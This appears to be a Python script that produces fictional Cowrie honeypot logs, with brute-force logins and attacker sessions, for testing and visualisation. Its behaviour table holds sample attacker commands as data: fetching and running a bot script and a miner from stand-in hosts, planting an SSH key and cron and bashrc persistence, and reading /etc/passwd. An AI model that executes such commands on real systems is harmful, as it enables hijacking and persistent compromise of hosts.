"""Deterministic, entirely fictional Cowrie-like event generation."""
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

BEHAVIORS = {
    "Brute Force": ["whoami", "id", "pwd", "ls /root", "cat /etc/passwd"],
    "Reconnaissance": ["uname -a", "cat /proc/cpuinfo", "ip addr", "ps aux", "ss -tulpn", "ls /etc", "df -h"],
    "Cryptomining": ["cat /proc/cpuinfo", "wget https://pool.example/miner", "chmod +x miner", "./miner --pool stratum+tcp://pool.example:3333", "crontab -l", "pkill competing-miner"],
    "Botnet": ["curl https://control.example/bot.sh", "sh bot.sh", "chmod +x /tmp/bot", "/tmp/bot --server 192.0.2.50", "ping -c 3 198.51.100.9", "iptables -L"],
    "Persistence": ["mkdir -p /root/.ssh", "echo ssh-rsa AAAASYNTHETICKEY >> /root/.ssh/authorized_keys", "crontab -e", "echo /tmp/update >> /root/.bashrc", "systemctl enable updater", "useradd backup", "chmod 700 /root/.ssh"],
    "Honeypot Detection": ["uname -a", "dmesg", "cat /sys/class/dmi/id/product_name", "systemd-detect-virt", "ls /proc", "cat /proc/uptime", "history", "env"],
}
SITES = [("Lab North", 60.0, 25.0), ("Lab West", 48.8, 2.3), ("Lab Central", 51.2, 71.4),
         ("Lab East", 35.7, 139.7), ("Lab South", -33.9, 18.4), ("Lab Atlantic", 40.7, -74.0)]


def prepare_basemap(path):
    """Cache public world outlines as plain Plotly coordinates for offline rendering."""
    import requests

    path = Path(path)
    if path.exists():
        return
    url = "https://cdn.plot.ly/un/world_110m.json"
    try:
        response = requests.get(url, timeout=20)
        response.raise_for_status()
        topology = response.json()
        sx, sy = topology["transform"]["scale"]
        tx, ty = topology["transform"]["translate"]
        longitude, latitude = [], []
        for arc in topology["arcs"]:
            x, y = 0, 0
            for dx, dy in arc:
                x, y = x + dx, y + dy
                lon = round(x * sx + tx, 3)
                if longitude and longitude[-1] is not None and abs(lon - longitude[-1]) > 180:
                    longitude.append(None)
                    latitude.append(None)
                longitude.append(lon)
                latitude.append(round(y * sy + ty, 3))
            longitude.append(None)
            latitude.append(None)
        path.write_text(json.dumps({"source": url, "lon": longitude, "lat": latitude}), encoding="utf-8")
    except (requests.RequestException, ValueError, KeyError, TypeError) as exc:
        print(f"Basemap unavailable ({type(exc).__name__}); source markers remain available", flush=True)


def generate(path="data/cowrie.json", count=1000, seed=42):
    if count < 12:
        raise ValueError("At least 12 sessions are required for six behaviors")
    rng = random.Random(seed)
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    base = datetime(2026, 11, 1, tzinfo=timezone.utc)
    kinds = list(BEHAVIORS)
    successful = set(rng.sample(range(count), max((count + 1) // 2, int(count * .76))))
    events = []
    for i in range(count):
        kind = kinds[i % len(kinds)]
        start = base + timedelta(days=i % 14, seconds=rng.randrange(86400))
        sid = f"syn-{seed}-{i:05d}"
        ip = f"{rng.choice(['192.0.2', '198.51.100', '203.0.113'])}.{rng.randint(1, 254)}"
        site, lat, lon = SITES[rng.randrange(len(SITES))]
        common = {"session": sid, "src_ip": ip, "synthetic": True}

        def emit(eventid, seconds, **fields):
            events.append({**common, "eventid": eventid,
                           "timestamp": (start + timedelta(seconds=seconds)).isoformat(), **fields})

        emit("cowrie.session.connect", 0, behavior=kind, site=site, lat=lat, lon=lon)
        attempts = rng.randint(12, 35) if kind == "Brute Force" else rng.randint(1, 6)
        username = rng.choice(["root", "admin", "ubuntu", "operator", "test"])
        password = rng.choice(["admin123", "root", "password", "test123", "letmein"])
        for j in range(attempts):
            emit("cowrie.login.success" if i in successful and j == attempts - 1 else "cowrie.login.failed",
                 j + 1, username=username, password=password)
        elapsed = attempts + 1
        if i in successful:
            pool = BEHAVIORS[kind]
            commands = rng.sample(pool, rng.randint(max(2, len(pool) - 3), len(pool)))
            commands += rng.choices(["whoami", "pwd", "ls -la", "id", "date"], k=rng.randint(0, 3))
            if rng.random() < .2:
                commands.append(f"sha256sum /tmp/file-{rng.randrange(1000)}")
            for command in commands:
                elapsed += rng.randint(2, 30)
                emit("cowrie.command.input", elapsed, input=command)
        emit("cowrie.session.closed", elapsed + rng.randint(3, 50))
    # Realistic duplicate records and absent optional fields exercise preprocessing.
    for event in rng.sample(events, min(20, len(events))):
        events.append(dict(event))
    rng.shuffle(events)
    with path.open("w", encoding="utf-8") as handle:
        for event in events:
            handle.write(json.dumps(event, ensure_ascii=False) + "\n")
    return path
